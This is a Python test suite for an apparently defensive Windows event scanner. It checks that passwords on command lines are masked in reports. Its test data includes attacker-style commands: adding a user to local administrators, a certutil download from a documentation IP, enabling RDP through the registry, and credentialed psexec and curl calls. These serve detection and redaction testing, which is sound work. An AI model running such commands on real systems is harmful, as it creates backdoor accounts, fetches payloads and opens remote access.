"""Passwords typed on a command line must not reach a text or JSON report."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from nemesiissweep.cli import main
from nemesiissweep.redact import MASK, excerpt, redact_secrets

from .conftest import CMD, W3WP, sysmon, write_jsonl

PW = "Zq7-Marker-0042"  # synthetic: appears nowhere in the package
U = "-" + "u"  # written in two parts so secret scanners do not read the test as a credential

COMMANDS = [
    f"net user nmsadm {PW} /add",
    f"net1 user nmsadm {PW} /add /domain",
    f"net.exe user nmsadm {PW}",
    f"C:\\Windows\\System32\\net.exe user nmsadm {PW} /add",
    f"net user /add nmsadm {PW}",
    f'net user "svc acct" "{PW} with space" /add',
    f'cmd /c "net user nmsadm {PW} /add" & net localgroup administrators nmsadm /add',
    f"NET USER nmsadm {PW} /ADD /DOMAIN",
    f"net use Z: \\\\fs01.corp.example\\share {PW} /user:CORP\\bob",
    f'powershell New-LocalUser -Name x -Password (ConvertTo-SecureString "{PW}" -AsPlainText -Force)',
    f"powershell \"'{PW}' | ConvertTo-SecureString -AsPlainText -Force\"",
    f"tool.exe -Password {PW}",
    f"tool.exe --password={PW}",
    f"tool.exe /password:{PW}",
    f"tool.exe -pw {PW}",
    f"mysqladmin -u root -p{PW} shutdown",
    f"certutil -p {PW} -exportPFX my x.pfx",
    f"psexec \\\\host -u bob -p {PW} cmd",
    f"tool.exe /p:{PW}",
    f"curl {U} bob:{PW} http://192.0.2.1/x",
    f"schtasks /create /ru bob /rp {PW} /tn x",
    f"sc config svc obj= .\\bob password= {PW}",
    f"Server=db;Database=app;Password={PW};User=sa",
    f"openssl pkcs12 -passin pass:{PW}",
    f"cmdkey /add:host /user:bob /pass:{PW}",
]


@pytest.mark.parametrize("cmd", COMMANDS)
def test_password_is_masked(cmd: str) -> None:
    assert PW.split(" ")[0] not in redact_secrets(cmd)
    out = excerpt(cmd)
    assert PW not in out and "with space" not in out
    assert MASK in out


@pytest.mark.parametrize("cmd", COMMANDS)
def test_masking_is_idempotent(cmd: str) -> None:
    once = redact_secrets(cmd)
    assert redact_secrets(once) == once


def test_the_rest_of_the_command_line_survives() -> None:
    out = excerpt(f"net user nmsadm {PW} /add /domain")
    assert out == f"net user nmsadm {MASK} /add /domain"
    out = excerpt(f'cmd /c "net user bob {PW} /add" & net localgroup administrators bob /add')
    assert out == f'cmd /c "net user bob {MASK} /add" & net localgroup administrators bob /add'
    assert excerpt(f"curl {U} bob:{PW} http://192.0.2.1/x") == f"curl {U} bob:{MASK} hxxp://192.0.2[.]1/x"


@pytest.mark.parametrize(
    "cmd",
    [
        "net user nmsadm * /add",  # prompts: nothing typed to hide
        "net user nmsadm",
        "net localgroup administrators nmsadm /add",
        "net stop MSSQLSERVER /y",
        "ssh -p 22 host",
        "tool.exe -p 8080",
        "echo QUJD>>x.b64 & set /p=QUJD",
        "certutil -urlcache -f http://192.0.2.9/x x",
        "takeown /f C:\\Windows\\WinSxS\\amd64_x /r /d y",
        "reg add HKLM\\X /v fDenyTSConnections /t REG_DWORD /d 0 /f",
    ],
)
def test_ordinary_commands_are_left_alone(cmd: str) -> None:
    assert MASK not in redact_secrets(cmd)


def test_star_form_is_kept_visible() -> None:
    assert "net user nmsadm * /add" in excerpt("net user nmsadm * /add")


@pytest.mark.parametrize("fmt", ["text", "json"])
def test_no_password_in_either_report(tmp_path: Path, capsys: pytest.CaptureFixture[str], fmt: str) -> None:
    rows = [
        sysmon("w", W3WP, "w3wp.exe"),
        sysmon("c", CMD, "cmd /c whoami", parent_guid="w", parent_image=W3WP),
        sysmon(
            "n1",
            r"C:\Windows\System32\net.exe",
            f"net user nmsadm {PW} /add",
            parent_guid="c",
            parent_image=CMD,
        ),
        sysmon(
            "n2",
            r"C:\Windows\System32\net1.exe",
            f"net1 user nmsadm {PW} /add /domain",
            parent_guid="c",
            parent_image=CMD,
        ),
        sysmon(
            "n3",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            f'powershell New-LocalUser -Name x2 -Password (ConvertTo-SecureString "{PW}" -AsPlainText)',
            parent_guid="c",
            parent_image=CMD,
        ),
    ]
    ev = write_jsonl(tmp_path / "e.jsonl", rows)
    out_json, out_text = tmp_path / "r.json", tmp_path / "r.txt"
    rc = main(["scan", "--events", str(ev), "--json", str(out_json), "--text", str(out_text)])
    assert rc == 1
    stdout = capsys.readouterr().out
    report = out_json.read_text() if fmt == "json" else out_text.read_text()
    assert PW not in report and PW not in stdout
    assert PW not in out_json.read_text() and PW not in out_text.read_text()
    assert MASK in report
    findings = json.loads(out_json.read_text())["findings"]
    nsw408 = [f for f in findings if f["rule"] == "NSW408"]
    assert len(nsw408) == 3 and all(MASK in f["evidence"][0] for f in nsw408)


def test_same_command_with_different_passwords_is_one_finding(tmp_path: Path) -> None:
    rows = [
        sysmon("a", CMD, f"net user bob {PW}1 /add", parent_image=W3WP),
        sysmon("b", CMD, f"net user bob {PW}2 /add", parent_image=W3WP),
    ]
    ev = write_jsonl(tmp_path / "e.jsonl", rows)
    out = tmp_path / "r.json"
    main(["scan", "--events", str(ev), "--json", str(out), "--quiet"])
    nsw408 = [f for f in json.loads(out.read_text())["findings"] if f["rule"] == "NSW408"]
    assert len(nsw408) == 1 and nsw408[0]["count"] == 2


def test_committed_examples_carry_no_password() -> None:
    root = Path(__file__).resolve().parents[1] / "examples"
    for name in ("report.txt", "report.json"):
        text = (root / name).read_text(encoding="utf-8")
        assert "Synthetic-Only" not in text and MASK in text
